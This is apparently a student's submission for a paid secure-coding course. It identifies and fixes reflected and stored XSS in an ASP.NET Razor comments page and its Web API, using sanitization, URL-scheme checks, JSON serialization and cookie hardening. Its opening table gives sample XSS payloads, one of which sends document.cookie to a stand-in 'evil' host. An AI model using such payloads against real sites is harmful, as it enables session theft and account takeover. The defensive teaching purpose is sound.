![Origen](https://img.shields.io/badge/Origen-Curso%20Empresa-blueviolet)
![Plataforma](https://img.shields.io/badge/Plataforma-softwareseguro.com.ar-informational)
![Módulo](https://img.shields.io/badge/M%C3%B3dulo-V%20XSS-blue)
![Objetivo](https://img.shields.io/badge/Objetivo-5%20Defensa%20.NET%20(Razor%2FWeb%20API)-green)
![Tipo](https://img.shields.io/badge/Tipo-Revisi%C3%B3n%20de%20c%C3%B3digo-informational)

# 🛡️ Objetivo 5 — Ejercicio de Defensa .NET: XSS en Razor y Web API (Output Encoding)

> ℹ️ **Nota:** Entrega del **Módulo V** del curso de ciberseguridad pagado por la empresa en la plataforma [softwareseguro.com.ar](https://courses.softwareseguro.com.ar).

---

## 1️⃣ Vulnerabilidades, tipo y payload

El módulo de comentarios tiene **cuatro puntos de inyección** (las **tres** XSS que pide la consigna + la URL `javascript:` que también se corrige):

| # | Ubicación | Tipo de XSS | Contexto de salida | Payload de ejemplo |
|---|---|---|---|---|
| **1** | `@Html.Raw(Request.Query["q"])` | **Reflejado** | Cuerpo HTML | `/comments?q=<img src=x onerror=alert(document.domain)>` |
| **2** | `<p>@Html.Raw(c.Body)</p>` *(marcador B)* | **Almacenado** | Cuerpo HTML | body = `<img src=x onerror=fetch('//evil/?c='+document.cookie)>` |
| **3** | `var currentUser = '@Model.CurrentUserName';` *(marcador C)* | **Almacenado** | **JavaScript** (string) | nombre = `';alert(document.domain);//`  o  `</script><script>alert(1)</script>` |
| **4** | `<a href="@c.Website">` | **Almacenado** | **URL / href** | website = `javascript:alert(document.cookie)` |

- **#1 y #2:** `Html.Raw` **desactiva la codificación** de Razor → el HTML del usuario se interpreta.
- **#3:** se arma JS **concatenando** el dato → se puede romper el string/el `</script>`. La codificación HTML por defecto **no es la correcta** para contexto JS.
- **#4:** `@c.Website` sí se codifica como atributo (no se puede romper la comilla), pero la codificación **no bloquea el esquema `javascript:`** → al hacer clic, ejecuta.

---

## 2️⃣ Código corregido

### `Comments.cshtml`

```razor
@page
@model CommentsModel

@* Razor codifica por defecto: SIN Html.Raw sobre datos del usuario *@
<h2>Resultados para: @Request.Query["q"]</h2>

@foreach (var c in Model.Comments)
{
    <div class="comment">
        <b>@c.Author</b>

        @* c.SafeBody ya fue saneado en el servidor con lista BLANCA (HtmlSanitizer).
           Solo por eso se emite como HTML; si no hiciera falta HTML, iría @c.Body (codificado). *@
        <p>@Html.Raw(c.SafeBody)</p>

        @* La URL se validó a http/https en el servidor; si no es válida, no se renderiza el link *@
        @if (!string.IsNullOrEmpty(c.Website))
        {
            <a href="@c.Website" rel="noopener noreferrer nofollow">Sitio del autor</a>
        }
    </div>
}

<script>
    // Dato hacia JS: serializar con JsonSerializer, NO concatenar.
    // Json.Serialize escapa <, >, &, ' y </script> -> seguro en contexto script.
    var currentUser = @Json.Serialize(Model.CurrentUserName);
    initWidget(currentUser);
</script>
```

### `CommentsController.cs`

```csharp
[Authorize]
[ApiController]
[Route("api/[controller]")]
public class CommentsController : ControllerBase
{
    private readonly AppDbContext _db;
    public CommentsController(AppDbContext db) => _db = db;

    // POST /api/comments
    [HttpPost]
    public async Task<IActionResult> Create(CommentDto dto)
    {
        // (A) Sanitizar el HTML con lista BLANCA (paquete NuGet HtmlSanitizer)
        var sanitizer = new HtmlSanitizer();
        sanitizer.AllowedTags.Clear();
        sanitizer.AllowedTags.UnionWith(new[] { "b", "i", "em", "strong", "p", "br" });
        sanitizer.AllowedAttributes.Clear();        // sin atributos -> sin on*, sin href/src peligrosos
        var safeBody = sanitizer.Sanitize(dto.Body ?? string.Empty);

        // (B) Validar la URL: solo http/https
        string? safeWebsite = null;
        if (Uri.TryCreate(dto.Website, UriKind.Absolute, out var uri) &&
            (uri.Scheme == Uri.UriSchemeHttp || uri.Scheme == Uri.UriSchemeHttps))
        {
            safeWebsite = uri.ToString();
        }

        var comment = new Comment
        {
            Author  = User.Identity!.Name!,
            SafeBody = safeBody,       // HTML ya saneado (lista blanca)
            Website = safeWebsite      // null si no era http/https
        };
        _db.Comments.Add(comment);
        await _db.SaveChangesAsync();
        return Ok(comment.Id);
    }
}

public record CommentDto(string Body, string Website);
```

### Bonus — endurecer la cookie de sesión (`Program.cs`)

```csharp
builder.Services.ConfigureApplicationCookie(o =>
{
    o.Cookie.HttpOnly     = true;                       // JS no puede leer la cookie
    o.Cookie.SameSite     = SameSiteMode.Lax;           // mitiga CSRF
    o.Cookie.SecurePolicy = CookieSecurePolicy.Always;  // solo HTTPS
});
```

---

## 3️⃣ ¿Por qué la codificación de salida depende del CONTEXTO?

`HtmlEncode` escapa `< > & " '` para el contexto **HTML** (cuerpo/atributo). Pero el dato puede terminar en otros contextos donde esas reglas **no aplican**:

- **Dentro de `<script>`:** el tokenizador de JavaScript **no decodifica entidades HTML**. `HtmlEncode('`'`)` → `&#39;`, y el JS ve literalmente `&#39;` (6 caracteres), no una comilla → **corrompe el dato** y, según el caso, **no neutraliza** la ruptura del string. Además hay que impedir que aparezca `</script>` (que el parser HTML sí cierra). Lo correcto: **codificación/serialización JS** (`JsonSerializer` / `Json.Serialize`).
- **En un `href`:** `HtmlEncode` evita romper la comilla del atributo, pero **no bloquea el esquema** `javascript:` / `data:` — son valores de URL sin caracteres HTML especiales, así que pasan intactos y el link ejecuta JS al hacer clic. Lo correcto: **validar el esquema** (solo `http`/`https`).

➡️ La defensa es **codificar/validar según dónde cae el dato** (cuerpo HTML, atributo, JS, URL, CSS), cada contexto con su regla.

---

## 4️⃣ ¿Por qué validar en la entrada NO reemplaza codificar en la salida?

- La vulnerabilidad ocurre **en la salida** (cuando el dato se inserta en la página, en un contexto). El mismo dato puede ser **inofensivo en un contexto y peligroso en otro**.
- La **validación de entrada** (p. ej. rechazar `<`) es tipo lista negra: se **evade** (encodings, mayúsculas, vectores sin `<`), rompe datos legítimos (`x < y`, apellidos con comillas) y **no cubre todos los contextos**.
- El dato puede entrar por **otra vía** que saltee el filtro (importación, otro endpoint, migración), pero **la codificación de salida siempre se aplica al renderizar**.
- Conclusión: validar entrada es **defensa en profundidad**, no un reemplazo. La cura es **codificación de salida contextual** (+ sanitización con lista blanca si se necesita HTML).

---

## 5️⃣ Bonus — ¿qué reduce `HttpOnly` + `SameSite` y qué NO?

- **`HttpOnly`:** impide que **JavaScript lea** la cookie (`document.cookie`) → corta el **robo/exfiltración directa del token** de sesión por XSS. **NO** impide que el JS inyectado **haga peticiones autenticadas** (el navegador adjunta la cookie solo), ni keylogging, ni phishing, ni acciones en el DOM. Reduce el robo de cookie, no el XSS.
- **`SameSite` (Lax/Strict):** mitiga **CSRF** (la cookie no viaja en requests cross-site). **NO** ayuda contra el XSS **mismo-origen**: el payload corre en el origen legítimo, así que sus requests **son same-site** y la cookie viaja igual.

➡️ Ambas flags reducen **parte** del impacto (robo de cookie, CSRF) pero **no eliminan el XSS**: el atacante sigue pudiendo **actuar como la víctima** dentro del origen. La verdadera solución es **evitar el XSS** (output encoding contextual, sanitización con lista blanca, CSP con `script-src 'self'`/nonces).
